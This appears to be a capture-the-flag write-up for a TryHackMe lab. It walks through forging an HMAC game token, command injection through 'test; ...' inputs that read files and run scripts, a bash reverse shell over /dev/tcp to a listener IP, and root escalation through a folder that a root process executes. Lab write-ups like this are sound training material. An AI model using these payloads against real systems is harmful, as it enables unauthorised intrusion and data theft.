# TryHackMe Advent of Cyber 2026 — Side Quest: Cypher Creek Ransom Portal

## Part I

Nmap -sC -sV 10.64.142.66

to scan for open ports and services

As we can see, the web app is running on 31337:

![1.png](images/1.png)

If you try to play this game, you will always lose. So, let’s use Burp to bypass the system.

We can see that the token is 34bc76c9e05ab8affc7733610b780eb16cd46cce8c31bd9ea367f77de0e03f61

If we go to see the page source we could see two interesting links:

/static/sha256 and /statc/game.js. The second one will reveal an interesting info:

![2.png](images/2.png)

yeti-loves-round-numbers

If we go to CyberChef. Choose HMAC for the recipe with the key from above and UTF8 and SHA256 (as we know from /static/sha256).

As I tested, this token  34bc76c9e05ab8affc7733610b780eb16cd46cce8c31bd9ea367f77de0e03f61 means “0”. It means that we need to modify it and change to let’s say 100 using the same cyberchef.

Now let’s go to burp and modify the intercepted request with our “100” token and change the score to 100 as well “ec8425c96f613570d7bdc5c513c6e579ee707a187adaf7826c33f237dbebccc9”:

![3.png](images/3.png)

Forward. Go back on the web and see:

![4.png](images/4.png)

Now go back to burp. Turn the Intercept off and go back to the browser. Enjoy your first flag:

![5.png](images/5.png)

## Part II

Now let’s test if RCE is possible here:

![6.png](images/6.png)

![7.png](images/7.png)

Yes! Let’s search for the files with grep “THM” (flag format) and common directories.

test; grep -rl "THM{" /opt /home /var /etc 2>/dev/null; echo DONE

Gotcha. There are two flags here: flag_enum.txt and user.txt flag. Let’s cat user.txt first:

test; cat /home/relay/user.txt; echo DONE

And then cat flag_enum.txt:

test; cat /opt/cypher-stream/flag_enum.txt; echo DONE

## Part III

Let’s run the processes:

test; ps aux; echo DONE

Process 608 seems interesting. It’s running as a root. Let’s look closer.

test; cat /opt/cypher-stream/keygen.py; echo DONE

Let’s run the script with the command:

test; python3 /opt/cypher-stream/keygen.py; echo DONE

We have an operator password now and can become an operator!

![8.png](images/8.png)

So now, let’s do a reverse shell. Set up a listener:

-nc -lvnp 4444 on your Kali

And upload the shell in the command line (replace the IP with your Kali IP).

test; bash -c 'bash -i >& /dev/tcp/10.67.132.169/4444 0>&1' &

su operator

And password 88986b5ea2e6d9c5

/bin/bash -i to stabilize:

ls -la /home/operator

cat /home/operator/operator.txt

## Part IV

Escalate privileges.

Spawn the shell and check permissions first:

python3 -c 'import pty; pty.spawn("/bin/bash")'

sudo -l

![9.png](images/9.png)

We can’t run sudo. Let’s check processes:

ps aux

Process 604 is what we need. It runs as root and automatically executes anything we drop into /home/operator/maintenance/ and we can use that to make root run a command for us.

We will write a small script into that folder to have root do the privileged work for us:

cat <<'EOF' > /home/operator/maintenance/pwn.sh

cp /root/root.txt /tmp/flag.txt

chmod 644 /tmp/flag.txt

EOF

Wait 10 sec and cat the flag.txt:

cat /tmp/flag.txt

